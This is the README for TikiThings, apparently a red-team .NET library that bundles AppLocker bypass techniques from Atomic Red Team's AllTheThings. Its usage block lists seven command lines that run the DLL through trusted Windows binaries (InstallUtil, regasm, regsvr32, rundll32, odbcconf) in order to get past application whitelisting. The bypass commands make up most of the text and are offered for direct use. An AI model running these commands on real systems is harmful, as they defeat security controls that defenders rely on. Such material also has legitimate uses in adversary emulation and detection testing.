TikiThings is a .NET Class Library that integrates AppLocker bypasses from [AllTheThings](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1117/src/AllTheThings.cs).

### Usage
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U TikiThings.dll
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /U TikiThings.dll
regsvr32 /s /u TikiThings.dll
regsvr32 /s TikiThings.dll
rundll32 TikiThings.dll,EntryPoint
odbcconf /s /a { REGSVR TikiThings.dll }
regsvr32 /s /n /i:"blah" TikiThings.dll
```